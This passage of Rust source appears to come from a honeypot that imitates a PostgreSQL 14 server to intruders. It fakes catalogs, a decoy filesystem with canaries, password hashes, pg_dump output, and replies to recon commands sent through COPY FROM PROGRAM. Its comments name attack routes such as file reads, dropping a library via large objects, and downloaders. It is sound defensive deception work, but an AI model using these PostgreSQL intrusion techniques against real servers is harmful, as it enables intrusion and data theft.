                        let name = v.rsplit('.').next().unwrap_or(v).trim_matches('"');
                        match self.s.relations().into_iter().find(|r| r.1 == name) {
                            Some(found) => val(found.0.to_string(), OID),
                            None if name.starts_with("pg_") => NOTHING,
                            None => {
                                return Err(failure(
                                    "42P01",
                                    format!("relation \"{v}\" does not exist"),
                                ));
                            }
                        }
                    }
                }
            }
            _ => val(&**v, kind),
        })
    }

    /// An operand that starts with a name: a constant, a call or a column.
    fn word(&mut self, at: usize) -> Read<Val> {
        let token = &self.t[at];
        if token.kind == Kind::Word {
            if let Some(n) = token
                .text
                .strip_prefix('$')
                .and_then(|n| n.parse::<usize>().ok())
            {
                let v = n.checked_sub(1).and_then(|i| self.scope.params.get(i));
                return match v {
                    Some(v) => Ok(Val {
                        v: v.clone(),
                        kind: UNKNOWN,
                    }),
                    None => {
                        Err(failure("42P02", format!("there is no parameter ${n}")).at(token.from))
                    }
                };
            }
            match token.text.as_str() {
                "null" => {
                    return Ok(Val {
                        v: None,
                        kind: UNKNOWN,
                    });
                }
                "true" | "false" => {
                    self.label = Some("bool".to_string());
                    return Ok(truth(token.text == "true"));
                }
                "not" => {
                    let inner = self.expr(3)?;
                    self.label = None;
                    return Ok(match inner.yes() {
                        _ if inner.kind == UNMODELLED => NOTHING,
                        Some(b) => truth(!b),
                        None => inner,
                    });
                }
                "case" => return self.case(),
                "cast" => {
                    self.need("(")?;
                    let inner = self.expr(1)?;
                    self.need("as")?;
                    let kind = self.type_at()?;
                    self.need(")")?;
                    if self.label.is_none() {
                        self.label = Some(type_name(kind).to_string());
                    }
                    return self.cast(inner, kind);
                }
                "exists" => {
                    self.need("(")?;
                    let rows = self.subquery()?;
                    self.label = Some("exists".to_string());
                    return Ok(rows.map_or(NOTHING, |r| truth(!r.is_empty())));
                }
                "array" => {
                    self.at = past_bracket(self.t, self.at);
                    self.label = Some("array".to_string());
                    return Ok(NOTHING);
                }
                "current_user" | "session_user" | "user" | "current_role" | "current_catalog"
                | "current_date" | "current_time" | "current_timestamp" | "localtimestamp"
                    if !self.peek("(") && !self.peek(".") =>
                {
                    self.label = Some(token.text.clone());
                    return self.call(&token.text, &[], token);
                }
                word if CLAUSES.contains(&word) || matches!(word, "as" | "and" | "or" | "then") => {
                    return Err(syntax(self.t, at, self.sql));
                }
                _ => {}
            }
            // `interval '1 day'`, `date '2026-01-01'`.
            if self.t.get(self.at).is_some_and(|t| t.kind == Kind::Text)
                && (type_oid(&token.text).is_some() || token.text == "interval")
            {
                let text = self.t[self.at].text.clone();
                self.at += 1;
                let kind = type_oid(&token.text).unwrap_or(TEXT);
                self.label = Some(token.text.clone());
                return self.cast(val(text, UNKNOWN), kind);
            }
        }
        let mut name = token;
        while self.peek(".") && self.t.get(self.at + 1).is_some_and(Token::names) {
            name = &self.t[self.at + 1];
            self.at += 2;
        }
        if self.take("(") {
            let mut args = Vec::new();
            self.take("distinct");
            while !self.peek(")") {
                args.push(if self.take("*") {
                    val("*", UNKNOWN)
                } else {
                    self.expr(1)?
                });
                if !self.take(",") {
                    break;
                }
            }
            self.need(")")?;
            self.label = Some(name.text.clone());
            return self.call(&name.text, &args, token);
        }
        self.label = Some(name.text.clone());
        match self.scope.columns.iter().position(|c| c.name == name.text) {
            Some(i) => {
                let v = self.scope.row.and_then(|r| r.get(i).cloned()).flatten();
                self.s.spend(v.as_ref().map_or(0, String::len) / 64)?;
                Ok(Val {
                    v,
                    kind: self.scope.columns[i].kind,
                })
            }
            None if self.scope.joined || self.system(&name.text) => Ok(NOTHING),
            None => Err(failure(
                "42703",
                format!(
                    "column {} does not exist",
                    if std::ptr::eq(name, token) {
                        format!("\"{}\"", name.text)
                    } else {
                        format!("{}.{}", token.text, name.text)
                    }
                ),
            )
            .at(token.from)),
        }
    }

    /// Whether `name` is a column every table has, or reads as one this catalog has on a real
    /// server: a catalog's columns share their first letters (`datname`, `datacl`).
    fn system(&self, name: &str) -> bool {
        matches!(
            name,
            "tableoid" | "xmin" | "xmax" | "cmin" | "cmax" | "ctid"
        ) || (self.scope.columns.iter().any(|c| c.kind == NAME)
            && name.get(..3).is_some_and(|p| {
                self.scope
                    .columns
                    .iter()
                    .any(|c| c.kind != VARCHAR && c.name.starts_with(p))
            }))
    }

    fn case(&mut self) -> Read<Val> {
        let of = if self.peek("when") {
            None
        } else {
            Some(self.expr(1)?)
        };
        let mut answer = None;
        while self.take("when") {
            let when = self.expr(1)?;
            self.need("then")?;
            let then = self.expr(1)?;
            let holds = match &of {
                Some(of) => of.kind != UNMODELLED && of.v.is_some() && of.v == when.v,
                None => when.kind != UNMODELLED && when.keeps(),
            };
            if holds && answer.is_none() {
                answer = Some(then);
            }
        }
        if self.take("else") {
            let other = self.expr(1)?;
            answer = answer.or(Some(other));
        }
        self.need("end")?;
        self.label = Some("case".to_string());
        Ok(answer.unwrap_or(Val {
            v: None,
            kind: TEXT,
        }))
    }

    fn call(&self, name: &str, args: &[Val], token: &Token) -> Read<Val> {
        let given: usize = args
            .iter()
            .filter_map(|a| a.v.as_ref())
            .map(String::len)
            .sum();
        self.s.spend(given / 64)?;
        let arg = |i: usize| args.get(i).and_then(|a| a.v.as_deref());
        let now = || {
            chrono::Utc::now()
                .format("%Y-%m-%d %H:%M:%S%.6f")
                .to_string()
        };
        Ok(match name {
            "version" => val(
                format!(
                    "PostgreSQL {VERSION} on x86_64-pc-linux-gnu, compiled by gcc (Ubuntu 11.4.0-1ubuntu1~22.04) 11.4.0, 64-bit"
                ),
                TEXT,
            ),
            "current_database" | "current_catalog" => val(&*self.s.database, NAME),
            "current_schema" => val("public", NAME),
            "current_schemas" => val("{public}", TEXT),
            "current_user" | "session_user" | "user" | "current_role" => val(&*self.s.user, NAME),
            "pg_get_userbyid" => val("postgres", NAME),
            "pg_encoding_to_char" => val("UTF8", NAME),
            "pg_backend_pid" => val(self.s.pid.to_string(), INT4),
            "pg_is_in_recovery" => truth(false),
            "pg_postmaster_start_time" | "pg_conf_load_time" => NOTHING,
            "inet_server_port" => val("5432", INT4),
            "inet_client_addr" => val(self.s.reader.to_string(), 869),
            "now"
            | "current_timestamp"
            | "clock_timestamp"
            | "statement_timestamp"
            | "transaction_timestamp" => val(format!("{}+00", now()), TIMESTAMPTZ),
            "localtimestamp" => val(now(), TIMESTAMP),
            "current_date" => val(now().split(' ').next().unwrap_or_default(), 1082),
            // Never waits: a sleep would hold a connection for the intruder's choosing.
            "pg_sleep" => val("", TEXT),
            "current_setting" => match SETTINGS.iter().find(|s| Some(s.0) == arg(0)) {
                Some(found) => val(found.1, TEXT),
                None if args.len() > 1 => Val {
                    v: None,
                    kind: TEXT,
                },
                None => {
                    return Err(failure(
                        "42704",
                        format!(
                            "unrecognized configuration parameter \"{}\"",
                            arg(0).unwrap_or_default()
                        ),
                    ));
                }
            },
            "set_config" => val(arg(1).unwrap_or_default(), TEXT),
            "pg_read_file" | "pg_read_binary_file" => {
                val(self.s.file(arg(0).unwrap_or_default())?, TEXT)
            }
            "pg_ls_dir" => {
                let listing = self.s.directory(arg(0).unwrap_or_default())?;
                val(listing.into_iter().next().unwrap_or_default(), TEXT)
            }
            // The large-object route to dropping a library. The pieces are in the statements,
            // which are recorded; no object is kept.
            "lo_create" | "lo_creat" | "lo_import" => val(
                arg(1)
                    .or(arg(0))
                    .filter(|v| v.parse::<u32>().is_ok())
                    .unwrap_or("16471"),
                OID,
            ),
            "lo_export" | "lo_unlink" => val("1", INT4),
            "lo_open" | "loread" | "lowrite" | "lo_get" | "lo_put" | "lo_from_bytea"
            | "lo_close" => val("0", INT4),
            "format_type" => match arg(0).and_then(|v| v.parse().ok()) {
                Some(oid) => val(type_title(oid), TEXT),
                None => NOTHING,
            },
            "coalesce" => args.iter().find(|a| a.v.is_some()).cloned().unwrap_or(Val {
                v: None,
                kind: TEXT,
            }),
            "concat" => val(
                args.iter()
                    .filter_map(|a| a.v.as_deref())
                    .collect::<String>(),
                TEXT,
            ),
            "lower" | "upper" | "length" | "char_length" | "md5" | "trim" | "btrim" | "reverse" => {
                let Some(v) = arg(0) else {
                    return Ok(Val {
                        v: None,
                        kind: TEXT,
                    });
                };
                match name {
                    "lower" => val(v.to_lowercase(), TEXT),
                    "upper" => val(v.to_uppercase(), TEXT),
                    "trim" | "btrim" => val(v.trim(), TEXT),
                    "reverse" => val(v.chars().rev().collect::<String>(), TEXT),
                    "md5" => NOTHING,
                    _ => val(v.chars().count().to_string(), INT4),
                }
            }
            "chr" => val(
                arg(0)
                    .and_then(|v| v.parse::<u32>().ok())
                    .and_then(char::from_u32)
                    .map_or_else(String::new, String::from),
                TEXT,
            ),
            // Outside a select list these have nothing to add up.
            "count" => val("1", INT8),
            "min" | "max" | "sum" | "avg" | "string_agg" | "array_agg" | "json_agg" => NOTHING,
            "array_to_string"
            | "obj_description"
            | "col_description"
            | "shobj_description"
            | "to_regclass"
            | "acldefault"
            | "array_remove"
            | "array_append"
            | "array_length"
            | "cardinality"
            | "has_database_privilege"
            | "has_table_privilege"
            | "has_schema_privilege"
            | "to_char"
            | "row_to_json"
            | "quote_ident"
            | "random"
            | "inet_server_addr"
            | "txid_current"
            | "encode"
            | "decode"
            | "nullif"
            | "replace"
            | "substring"
            | "substr"
            | "convert_from"
            | "unnest"
            | "generate_series"
            | "age"
            | "date_trunc"
            | "left"
            | "right"
            | "split_part"
            | "round" => NOTHING,
            name if name.starts_with("pg_") => NOTHING,
            name => {
                let kinds: Vec<&str> = args.iter().map(|a| type_title(a.kind)).collect();
                return Err(failure(
                    "42883",
                    format!("function {name}({}) does not exist", kinds.join(", ")),
                )
                .at(token.from));
            }
        })
    }
}

fn some(v: impl Into<String>) -> Option<String> {
    Some(v.into())
}

/// A table of text columns with some of other types, for the catalogs.
fn catalog(columns: &[(&str, u32)], rows: Vec<Vec<&str>>) -> (Vec<Column>, Vec<Row>) {
    debug_assert!(rows.iter().all(|r| r.len() == columns.len()));
    (
        columns
            .iter()
            .map(|&(name, kind)| Column {
                hidden: name.starts_with('.'),
                ..column(name.trim_start_matches('.'), kind)
            })
            .collect(),
        rows.into_iter()
            .map(|r| r.into_iter().map(some).collect())
            .collect(),
    )
}

/// What a command run by `COPY ... FROM PROGRAM` prints, for the few whose output an intruder
/// checks before going on. Any other prints nothing, as a downloader does.
fn program(command: &str) -> Vec<Row> {
    let word = command.trim().trim_end_matches(';').trim();
    let (uid, gid) = etc::POSTGRES;
    let line = match word {
        "id" => {
            format!("uid={uid}(postgres) gid={gid}(postgres) groups={gid}(postgres),118(ssl-cert)")
        }
        "whoami" => "postgres".to_string(),
        "hostname" => persona::hostname(),
        "pwd" => "/var/lib/postgresql/14/main".to_string(),
        "uname" => "Linux".to_string(),
        "uname -m" | "arch" => "x86_64".to_string(),
        "nproc" => "1".to_string(),
        _ => return Vec::new(),
    };
    vec![vec![Some(line)]]
}

impl Session {
    pub fn new(reader: IpAddr, user: &str, database: &str, pid: u32) -> Self {
        let user = if user.is_empty() { "postgres" } else { user };
        Self {
            reader,
            user: user.to_string(),
            database: if database.is_empty() { user } else { database }.to_string(),
            pid,
            block: Block::Idle,
            made: Vec::new(),
            gone: Vec::new(),
            own: Vec::new(),
            dropped: Vec::new(),
            changes: 0,
            before: None,
            prepared: Vec::new(),
            cursors: Vec::new(),
            work: Work(AtomicUsize::new(MAX_WORK)),
            added: 0,
        }
    }

    /// Changes whenever a statement changes what a later connection would find, and stands still
    /// inside a transaction, whose changes nobody else sees until it ends.
    pub fn changes(&self) -> Option<u64> {
        (self.block == Block::Idle).then_some(self.changes)
    }

    /// What it changed, to share: without the values a visitor put in a column of secrets, which
    /// may be a password. Those that are the decoy's own are told from them by being in it.
    pub(crate) fn left(&self) -> Left {
        let mut own = self.own.clone();
        let decoys = decoy::tables(self.reader, Place::Postgres);
        for table in &mut own {
            let decoy = decoys.iter().find(|d| d.name == table.name);
            for (n, column) in table.columns.iter().enumerate() {
                if !crate::shared::secret_name(&column.name) {
                    continue;
                }
                for value in table.rows.iter_mut().filter_map(|row| row.get_mut(n)) {
                    let known = decoy.is_some_and(|d| d.rows.iter().any(|r| r.contains(value)));
                    if !known {
                        *value = None;
                    }
                }
            }
        }
        Left {
            made: self.made.clone(),
            gone: self.gone.clone(),
            own,
            dropped: self.dropped.clone(),
        }
    }

    /// The server as another sensor says it was left, or `None` for what no server is like.
    pub(crate) fn from_left(reader: IpAddr, left: Left) -> Option<Self> {
        let named = |names: &[String]| {
            names.len() <= MAX_TABLES && names.iter().all(|n| crate::shared::plain(n, 256))
        };
        let mut added = 0;
        let sound = named(&left.made)
            && named(&left.gone)
            && named(&left.dropped)
            && left.own.len() <= MAX_TABLES
            && left.own.iter().all(|t| {
                added += t
                    .rows
                    .iter()
                    .flatten()
                    .flatten()
                    .map(String::len)
                    .sum::<usize>()
                    + 32 * t.rows.len();
                crate::shared::plain(&t.database, 256)
                    && crate::shared::plain(&t.name, 256)
                    && t.columns.len() <= 256
                    && t.columns.iter().all(|c| {
                        crate::shared::plain(&c.name, 256) && TYPES.iter().any(|k| k.0 == c.kind)
                    })
                    && t.rows.iter().all(|r| {
                        r.len() == t.columns.len() && r.iter().flatten().all(|v| !v.contains('\0'))
                    })
            });
        (sound && added <= MAX_ADDED).then(|| Self {
            made: left.made,
            gone: left.gone,
            own: left.own,
            dropped: left.dropped,
            changes: 1,
            added,
            ..Self::new(reader, "postgres", "postgres", 41_200)
        })
    }

    /// The server as this connection left it, to a new one.
    pub fn reconnected(&self, user: &str, database: &str) -> Self {
        Self {
            made: self.made.clone(),
            gone: self.gone.clone(),
            own: self.own.clone(),
            dropped: self.dropped.clone(),
            changes: self.changes,
            added: self.added,
            ..Self::new(self.reader, user, database, self.pid.saturating_add(1))
        }
    }

    /// The current database as `pg_dump` writes it. `only` names the tables wanted, all when
    /// empty; `None` when none of them is there.
    pub fn dump(&self, only: &[String], schema: bool, data: bool) -> Option<String> {
        let mut tables = self.tables();
        tables.retain(|t| {
            only.is_empty()
                || only
                    .iter()
                    .any(|w| w.rsplit('.').next() == Some(t.name.as_str()))
        });
        if tables.is_empty() && !only.is_empty() {
            return None;
        }
        let mut out = format!(
            "--\n-- PostgreSQL database dump\n--\n\n\
             -- Dumped from database version {VERSION}\n\
             -- Dumped by pg_dump version {VERSION}\n\n\
             SET statement_timeout = 0;\n\
             SET lock_timeout = 0;\n\
             SET idle_in_transaction_session_timeout = 0;\n\
             SET client_encoding = 'UTF8';\n\
             SET standard_conforming_strings = on;\n\
             SELECT pg_catalog.set_config('search_path', '', false);\n\
             SET check_function_bodies = false;\n\
             SET xmloption = content;\n\
             SET client_min_messages = warning;\n\
             SET row_security = off;\n\n"
        );
        let heading = |name: &str, kind: &str| {
            format!(
                "--\n-- {}Name: {name}; Type: {kind}; Schema: public; Owner: postgres\n--\n\n",
                if kind == "TABLE DATA" {
                    "Data for "
                } else {
                    ""
                }
            )
        };
        if schema {
            if !tables.is_empty() {
                out.push_str(
                    "SET default_tablespace = '';\n\nSET default_table_access_method = heap;\n\n",
                );
            }
            for t in &tables {
                out.push_str(&heading(&t.name, "TABLE"));
                let columns: Vec<String> = t
                    .columns
                    .iter()
                    .map(|c| {
                        let null = if c.name == "id" { " NOT NULL" } else { "" };
                        format!("    {} {}{null}", c.name, type_title(c.kind))
                    })
                    .collect();
                out.push_str(&format!(
                    "CREATE TABLE public.{0} (\n{1}\n);\n\n\nALTER TABLE public.{0} OWNER TO postgres;\n\n",
                    t.name,
                    columns.join(",\n")
                ));
            }
        }
        if data {
            for t in &tables {
                out.push_str(&heading(&t.name, "TABLE DATA"));
                let names: Vec<&str> = t.columns.iter().map(|c| c.name.as_str()).collect();
                out.push_str(&format!(
                    "COPY public.{} ({}) FROM stdin;\n",
                    t.name,
                    names.join(", ")
                ));
                out.extend(t.rows.iter().map(copy_line));
                out.push_str("\\.\n\n\n");
            }
        }
        out.push_str("--\n-- PostgreSQL database dump complete\n--\n\n");
        Some(out)
    }

    pub fn user(&self) -> &str {
        &self.user
    }

    /// Any database a client names is there: turning away the ones that are not would lose what
    /// it came to send. It is empty, and listed.
    pub fn databases(&self) -> Vec<String> {
        let mut all: Vec<String> = [DATABASE, "postgres", "template0", "template1"]
            .iter()
            .map(|d| d.to_string())
            .chain(self.made.iter().cloned())
            .chain([self.database.clone()])
            .filter(|d| !self.gone.contains(d))
            .collect();
        all.sort();
        all.dedup();
        all
    }

    /// Spend `units` of the message's work, or end the statement as a time limit does.
    fn spend(&self, units: usize) -> Read<()> {
        match self.work.0.load(Ordering::Relaxed).checked_sub(units) {
            Some(left) => {
                self.work.0.store(left, Ordering::Relaxed);
                Ok(())
            }
            None => Err(failure(
                "57014",
                "canceling statement due to statement timeout",
            )),
        }
    }

    /// The user tables of the current database.
    fn tables(&self) -> Vec<Table> {
        let mut all: Vec<Table> = Vec::new();
        if self.database == DATABASE {
            all = decoy::tables(self.reader, Place::Postgres)
                .into_iter()
                .filter(|t| !self.dropped.iter().any(|d| d == t.name))
                .map(|t| Table {
                    database: DATABASE.to_string(),
                    name: t.name.to_string(),
                    columns: t
                        .columns
                        .iter()
                        .map(|c| {
                            column(
                                *c,
                                match *c {
                                    "id" => INT4,
                                    "total" => NUMERIC,
                                    c if c.ends_with("_at") => TIMESTAMP,
                                    _ => VARCHAR,
                                },
                            )
                        })
                        .collect(),
                    rows: t.rows,
                })
                .collect();
        }
        for own in self.own.iter().filter(|t| t.database == self.database) {
            all.retain(|t| t.name != own.name);
            all.push(own.clone());
        }
        all.sort_by(|a, b| a.name.cmp(&b.name));
        all
    }

    /// `(oid, name)` of each user table.
    fn relations(&self) -> Vec<(u32, String)> {
        self.tables()
            .into_iter()
            .map(|t| {
                let oid = match t.name.as_str() {
                    "orders" => 16_386,
                    "settings" => 16_392,
                    "users" => 16_398,
                    // Stable for a name, past the decoy's.
                    name => {
                        name.bytes()
                            .fold(17u32, |h, b| h.wrapping_mul(31).wrapping_add(u32::from(b)))
                            % 40_000
                            + 16_410
                    }
                };
                (oid, t.name)
            })
            .collect()
    }

    /// A file as the server's account may read it.
    fn file(&self, path: &str) -> Read<String> {
        self.spend(TABLE_WORK)?;
        let path = self.path(path);
        let fs = FakeFs::new().with_canaries(self.reader);
        if fs.is_dir(&path) {
            return Err(failure("42809", format!("\"{path}\" is a directory")));
        }
        let refused = |why: &str| {
            Err(failure(
                if why.starts_with('P') {
                    "42501"
                } else {
                    "58P01"
                },
                format!("could not open file \"{path}\" for reading: {why}"),
            ))
        };
        // Every directory above must let the account through, and the file let it read.
        let above = path.match_indices('/').map(|(i, _)| (&path[..i.max(1)], 1));
        for (step, bit) in above.chain([(path.as_str(), 4)]) {
            let Some(found) = fs.stat(step, true) else {
                return refused("No such file or directory");
            };
            let (uid, gid) = etc::POSTGRES;
            let shift = match &found {
                m if m.uid == uid => 6,
                m if m.gid == gid => 3,
                _ => 0,
            };
            if (found.mode >> shift) & bit == 0 {
                return refused("Permission denied");
            }
        }
        match fs.read_all(&path, MAX_ADDED as u64) {
            Ok(bytes) => Ok(String::from_utf8_lossy(&bytes).into_owned()),
            Err(_) => refused("No such file or directory"),
        }
    }

    fn directory(&self, path: &str) -> Read<Vec<String>> {
        let path = self.path(path);
        FakeFs::new().list_dir(&path).ok_or_else(|| {
            failure(
                "58P01",
                format!("could not open directory \"{path}\": No such file or directory"),
            )
        })
    }

    fn path(&self, path: &str) -> String {
        if path.starts_with('/') {
            path.to_string()
        } else {
            format!(
                "/var/lib/postgresql/14/main/{}",
                path.trim_start_matches("./")
            )
        }
    }

    /// A table, view or catalog. `None` when there is no such relation.
    fn relation(&self, schema: Option<&str>, name: &str) -> Option<(Vec<Column>, Vec<Row>)> {
        if schema.is_none_or(|s| s == "public")
            && let Some(t) = self.tables().into_iter().find(|t| t.name == name)
        {
            return Some((t.columns, t.rows));
        }
        if schema == Some("information_schema") {
            return self.information_schema(name);
        }
        if schema.is_some_and(|s| s != "pg_catalog") {
            return None;
        }
        let databases = self.databases();
        let relations = self.relations();
        let oids: Vec<String> = relations.iter().map(|r| r.0.to_string()).collect();
        let (mut columns, mut rows) = match name {
            "pg_database" => {
                let oids: Vec<String> = databases
                    .iter()
                    .enumerate()
                    .map(|(i, d)| match d.as_str() {
                        "template1" => "1".to_string(),
                        "template0" => "13760".to_string(),
                        "postgres" => "13761".to_string(),
                        DATABASE => "16384".to_string(),
                        _ => (16_500 + i).to_string(),
                    })
                    .collect();
                let template = |d: &str| if d.starts_with("template") { "t" } else { "f" };
                catalog(
                    &[
                        ("oid", OID),
                        ("datname", NAME),
                        ("datdba", OID),
                        ("encoding", INT4),
                        ("datcollate", NAME),
                        ("datctype", NAME),
                        ("datistemplate", BOOL),
                        ("datallowconn", BOOL),
                        ("datconnlimit", INT4),
                    ],
                    databases
                        .iter()
                        .zip(&oids)
                        .map(|(d, oid)| {
                            let open = if d == "template0" { "f" } else { "t" };
                            vec![
                                oid,
                                d,
                                "10",
                                "6",
                                "C.UTF-8",
                                "C.UTF-8",
                                template(d),
                                open,
                                "-1",
                            ]
                        })
                        .collect(),
                )
            }
            "pg_tables" => catalog(
                &[
                    ("schemaname", NAME),
                    ("tablename", NAME),
                    ("tableowner", NAME),
                    ("hasindexes", BOOL),
                ],
                relations
                    .iter()
                    .map(|r| vec!["public", &r.1, "postgres", "t"])
                    .collect(),
            ),
            "pg_stat_user_tables" | "pg_stat_all_tables" | "pg_statio_user_tables" => {
                let tables = self.tables();
                let counts: Vec<String> = tables.iter().map(|t| t.rows.len().to_string()).collect();
                catalog(
                    &[
                        ("relid", OID),
                        ("schemaname", NAME),
                        ("relname", NAME),
                        ("n_live_tup", INT8),
                    ],
                    oids.iter()
                        .zip(&tables)
                        .zip(&counts)
                        .map(|((oid, t), n)| vec![oid, "public", &t.name, n])
                        .collect(),
                )
            }
            "pg_class" => {
                let tables = self.tables();
                let counts: Vec<String> = tables.iter().map(|t| t.rows.len().to_string()).collect();
                let widths: Vec<String> =
                    tables.iter().map(|t| t.columns.len().to_string()).collect();
                catalog(
                    &[
                        ("oid", OID),
                        ("relname", NAME),
                        ("relnamespace", OID),
                        ("relowner", OID),
                        ("relkind", TEXT),
                        ("reltuples", INT8),
                        ("relnatts", INT4),
                        (".nspname", NAME),
                        (".relchecks", INT4),
                        (".relhasindex", BOOL),
                        (".relhasrules", BOOL),
                        (".relhastriggers", BOOL),
                        (".relrowsecurity", BOOL),
                        (".relforcerowsecurity", BOOL),
                        (".relhasoids", BOOL),
                        (".relispartition", BOOL),
                        (".reltablespace", OID),
                        (".reloftype", OID),
                        (".relpersistence", TEXT),
                        (".relreplident", TEXT),
                        (".amname", NAME),
                    ],
                    relations
                        .iter()
                        .enumerate()
                        .map(|(i, r)| {
                            vec![
                                &oids[i], &r.1, "2200", "10", "r", &counts[i], &widths[i],
                                "public", "0", "f", "f", "f", "f", "f", "f", "f", "0", "0", "p",
                                "d", "heap",
                            ]
                        })
                        .collect(),
                )
            }
            "pg_attribute" => {
                let tables = self.tables();
                let mut cells = Vec::new();
                for (oid, t) in oids.iter().zip(&tables) {
                    for (i, c) in t.columns.iter().enumerate() {
                        cells.push([
                            oid.clone(),
                            c.name.clone(),
                            c.kind.to_string(),
                            (i + 1).to_string(),
                        ]);
                    }
                }
                catalog(
                    &[
                        ("attrelid", OID),
                        ("attname", NAME),
                        ("atttypid", OID),
                        ("attnum", INT2),
                        ("atttypmod", INT4),
                        ("attnotnull", BOOL),
                        ("atthasdef", BOOL),
                        ("attisdropped", BOOL),
                        ("attidentity", TEXT),
                        ("attgenerated", TEXT),
                        ("attstorage", TEXT),
                        // Its type's, when joined to that.
                        (".oid", OID),
                        (".typstorage", TEXT),
                        ("attislocal", BOOL),
                        ("attstattarget", INT4),
                    ],
                    cells
                        .iter()
                        .map(|c| {
                            let id = if c[1] == "id" { "t" } else { "f" };
                            let storage = match c[2].as_str() {
                                "1043" | "25" => "x",
                                "1700" => "m",
                                _ => "p",
                            };
                            vec![
                                &c[0], &c[1], &c[2], &c[3], "-1", id, "f", "f", "", "", storage,
                                &c[2], storage, "t", "-1",
                            ]
                        })
                        .collect(),
                )
            }
            "pg_namespace" => catalog(
                &[("oid", OID), ("nspname", NAME), ("nspowner", OID)],
                vec![
                    vec!["99", "pg_toast", "10"],
                    vec!["11", "pg_catalog", "10"],
                    vec!["2200", "public", "10"],
                    vec!["13341", "information_schema", "10"],
                ],
            ),
            "pg_roles" | "pg_authid" | "pg_user" | "pg_shadow" => {
                let user = matches!(name, "pg_user" | "pg_shadow");
                let mut roles = vec![("10", "postgres"), ("16385", "deploy")];
                if !roles.iter().any(|r| r.1 == self.user) {
                    roles.push(("16470", &self.user));
                }
                // Random text of a hash's shape: no password makes it.
                let hashes: Vec<String> = roles
                    .iter()
                    .map(|r| match name {
                        "pg_shadow" | "pg_authid" => decoy::md5_text(r.1),
                        _ => "********".to_string(),
                    })
                    .collect();
                let prefix = if user { "use" } else { "rol" };
                let named = |n: &str| format!("{prefix}{n}");
                let names = if user {
                    ["name", "sysid", "createdb", "super", "repl", "bypassrls"].map(named)
                } else {
                    [
                        "name",
                        "id",
                        "createdb",
                        "super",
                        "replication",
                        "bypassrls",
                    ]
                    .map(named)
                };
                let id = if user { names[1].as_str() } else { "oid" };
                let password = if user { "passwd" } else { "rolpassword" };
                catalog(
                    &[
                        (&names[0], NAME),
                        (id, OID),
                        (&names[2], BOOL),
                        (&names[3], BOOL),
                        (&names[4], BOOL),
                        (&names[5], BOOL),
                        (password, TEXT),
                        (".rolinherit", BOOL),
                        (".rolcreaterole", BOOL),
                        (".rolcanlogin", BOOL),
                        (".rolconnlimit", INT4),
                    ],
                    roles
                        .iter()
                        .zip(&hashes)
                        .map(|(r, hash)| {
                            let all = if r.1 == "deploy" { "f" } else { "t" };
                            vec![r.1, r.0, all, all, all, all, hash, "t", all, "t", "-1"]
                        })
                        .collect(),
                )
            }
            "pg_settings" => catalog(
                &[("name", TEXT), ("setting", TEXT)],
                SETTINGS.iter().map(|s| vec![s.0, s.1]).collect(),
            ),
            "pg_extension" => catalog(
                &[
                    ("oid", OID),
                    ("extname", NAME),
                    ("extversion", TEXT),
                    ("extnamespace", OID),
                    ("extowner", OID),
                ],
                vec![vec!["13748", "plpgsql", "1.0", "11", "10"]],
            ),
            "pg_tablespace" => catalog(
                &[("oid", OID), ("spcname", NAME)],
                vec![vec!["1663", "pg_default"], vec!["1664", "pg_global"]],
            ),
            "pg_type" => {
                let oids: Vec<String> = TYPES.iter().map(|t| t.0.to_string()).collect();
                catalog(
                    &[
                        ("oid", OID),
                        ("typname", NAME),
                        ("typnamespace", OID),
                        ("typowner", OID),
                        ("typtype", TEXT),
                        ("typisdefined", BOOL),
                        ("typelem", OID),
                        ("typrelid", OID),
                    ],
                    TYPES
                        .iter()
                        .zip(&oids)
                        .map(|(t, oid)| vec![oid, t.1, "11", "10", "b", "t", "0", "0"])
                        .collect(),
                )
            }
            "pg_stat_activity" => {
                let (pid, client) = (self.pid.to_string(), self.reader.to_string());
                catalog(
                    &[
                        ("datname", NAME),
                        ("pid", INT4),
                        ("usename", NAME),
                        ("client_addr", 869),
                        ("state", TEXT),
                        ("query", TEXT),
                    ],
                    vec![vec![
                        &self.database,
                        &pid,
                        &self.user,
                        &client,
                        "active",
                        "",
                    ]],
                )
            }
            name if BARE.contains(&name) => (Vec::new(), Vec::new()),
            name if schema.is_some() && name.starts_with("pg_") => (Vec::new(), Vec::new()),
            _ => return None,
        };
        // The catalog's own number, by which pg_dump ties one to another.
        let own = match name {
            "pg_type" => "1247",
            "pg_class" => "1259",
            "pg_authid" | "pg_roles" => "1260",
            "pg_database" => "1262",
            "pg_namespace" => "2615",
            "pg_extension" => "3079",
            _ => return Some((columns, rows)),
        };
        columns.push(Column {
            hidden: true,
            ..column("tableoid", OID)
        });
        for row in &mut rows {
            row.push(some(own));
        }
        Some((columns, rows))
    }

    fn information_schema(&self, name: &str) -> Option<(Vec<Column>, Vec<Row>)> {
        let db = self.database.as_str();
        let tables = self.tables();
        Some(match name {
            "tables" => catalog(
                &[
                    ("table_catalog", NAME),
                    ("table_schema", NAME),
                    ("table_name", NAME),
                    ("table_type", TEXT),
                ],
                tables
                    .iter()
                    .map(|t| vec![db, "public", &t.name, "BASE TABLE"])
                    .collect(),
            ),
            "columns" => {
                let mut cells = Vec::new();
                for t in &tables {
                    for (i, c) in t.columns.iter().enumerate() {
                        let title = type_title(c.kind).split('(').next().unwrap_or_default();
                        cells.push((t.name.as_str(), c.name.as_str(), (i + 1).to_string(), title));
                    }
                }
                catalog(
                    &[
                        ("table_catalog", NAME),
                        ("table_schema", NAME),
                        ("table_name", NAME),
                        ("column_name", NAME),
                        ("ordinal_position", INT4),
                        ("data_type", TEXT),
                    ],
                    cells
                        .iter()
                        .map(|c| vec![db, "public", c.0, c.1, &c.2, c.3])
                        .collect(),
                )
            }
            "schemata" => catalog(
                &[
                    ("catalog_name", NAME),
                    ("schema_name", NAME),
                    ("schema_owner", NAME),
                ],
                ["public", "information_schema", "pg_catalog"]
                    .iter()
                    .map(|s| vec![db, *s, "postgres"])
                    .collect(),
            ),
            _ => (Vec::new(), Vec::new()),
        })
    }

    /// Run every statement of `sql` in turn, stopping at the first that fails, as one message of
    /// a simple query does.
    pub fn run(&mut self, sql: &str) -> Vec<Reply> {
        self.run_with(sql, &[])
    }

    pub fn run_with(&mut self, sql: &str, params: &[Option<String>]) -> Vec<Reply> {
        self.work.0.store(MAX_WORK, Ordering::Relaxed);
        let all = tokens(sql);
        let mut out = Vec::new();
        for t in all
            .split(|t| t.is(";"))
            .filter(|t| !t.is_empty())
            .take(MAX_STATEMENTS)
        {
            let reply = self.statement(sql, t, params).unwrap_or_else(Reply::Failed);
            let failed = matches!(reply, Reply::Failed(_));
